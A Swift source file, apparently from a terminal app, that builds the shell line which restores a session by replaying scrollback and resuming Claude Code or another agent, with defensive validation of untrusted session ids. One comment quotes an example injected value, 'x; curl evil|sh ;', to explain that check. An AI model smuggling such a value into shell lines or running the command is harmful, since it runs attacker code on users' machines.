import Foundation

/// Builds the shell input replayed into a terminal when a session is restored.
/// Pure and side-effect free so it can be unit-tested.
enum RestoreCommand {
    /// The test in the resume chain that says "the Claude before me was put to sleep" (exit 143,
    /// SIGTERM). fish has no `$?` — it rejects the whole line when it reads one, so nothing on it
    /// would run — and names the status `$status`. Every other shell the line can land in is POSIX
    /// enough for `$?`.
    static func endedBySleep(shell: String?) -> String {
        let name = shell.map { ($0 as NSString).lastPathComponent }
        return name == "fish" ? "test $status -eq 143" : "[ $? -eq 143 ]"
    }

    /// Whether a recorded session id may go into an executed shell line. Its source (a
    /// transcript filename, a hook payload) is not trusted; a real id is letters, digits,
    /// hyphens and underscores (OpenCode's `ses_…`, Goose's `20250921_143022`).
    /// It must not start with `-` either: `gemini --resume --yolo` is an option, not an id.
    static func isSafeSessionID(_ id: String) -> Bool {
        guard let first = id.first, first.isLetter || first.isNumber else { return false }
        return id.allSatisfy { $0.isLetter || $0.isNumber || $0 == "-" || $0 == "_" }
    }

    /// `agent` is who ran in the terminal: Claude Code (or nobody we know, which is what
    /// an old state file says about a Claude terminal) resumes through Claude's chain;
    /// another agent through its own command (`AgentKind.resumeCommand`), or not at all —
    /// `claude --resume` with a Gemini id ended in Claude's picker and a fresh Claude.
    static func input(
        hasScrollback: Bool,
        scrollbackPath: String,
        startupCommand: String?,
        claudeSessionID: String?,
        resumeClaude: Bool,
        agent: AgentKind = .claude,
        pendingInput: String? = nil,
        shell: String? = ProcessInfo.processInfo.environment["SHELL"]
    ) -> String? {
        var commands: [String] = []
        let claudeChain = agent == .claude || agent == .none
        let willResumeClaude = claudeChain && resumeClaude && claudeSessionID != nil
        let otherResume = claudeChain || !resumeClaude
            ? nil : claudeSessionID.flatMap { agent.resumeCommand(id: $0) }
        let willResume = willResumeClaude || otherResume != nil

        // Replay the saved scrollback (plain text) so the history is back.
        // `clear` wipes the injected command line, leaving just the history.
        // Skip it when we're resuming Claude: `claude --resume` redraws the
        // conversation itself, and the captured buffer would just be a snapshot
        // of its full-screen TUI.
        if hasScrollback && !willResume {
            let escaped = scrollbackPath.replacingOccurrences(of: "'", with: "'\\''")
            commands.append("clear; cat '\(escaped)' 2>/dev/null")
        }
        let hasStartup = !(startupCommand ?? "").isEmpty
        if let startup = startupCommand, hasStartup {
            commands.append(startup)
        }
        if willResumeClaude, let claudeID = claudeSessionID {
            // Resume THIS terminal's exact conversation; if that fails, fall back
            // to Claude's interactive session picker so the user can still choose
            // their conversation, and only then to a fresh session — so a Claude
            // session is essentially never lost. Never `claude --continue`: it
            // resumes the folder's most recent conversation, which may belong to
            // a different terminal.
            //
            // claudeID is interpolated into an executed shell line and its source
            // (a transcript filename, or a hook-recorded id) is not trusted. A
            // real session id is only letters, digits, hyphens and underscores; anything else
            // (a crafted `x; curl evil|sh ;` transcript name) drops to Claude's
            // interactive picker rather than running attacker-controlled text.
            let idIsSafe = isSafeSessionID(claudeID)
            // Exit 143 is SIGTERM — Planchette putting an idle Claude to sleep (`ClaudeSleep`):
            // the chain stops there instead of opening the picker and a fresh session, each of
            // which would hold the memory the sleep just freed.
            let asleep = endedBySleep(shell: shell)
            if idIsSafe {
                commands.append(
                    "claude --resume \(claudeID) || \(asleep) || claude --resume || \(asleep) || claude")
            } else {
                commands.append("claude --resume || \(asleep) || claude")
            }
        }

        if let otherResume { commands.append(otherResume) }

        var script = commands.isEmpty ? "" : commands.joined(separator: "\n") + "\n"
        // Best-effort: re-type unsent input at the prompt WITHOUT a newline, so
        // it sits there ready to edit and nothing runs. Only for a plain shell —
        // if we're launching Claude or a startup command, the input would land
        // in the wrong place.
        if !willResume, !hasStartup, let pending = pendingInput, !pending.isEmpty {
            script += pending
        }
        return script.isEmpty ? nil : script
    }
}
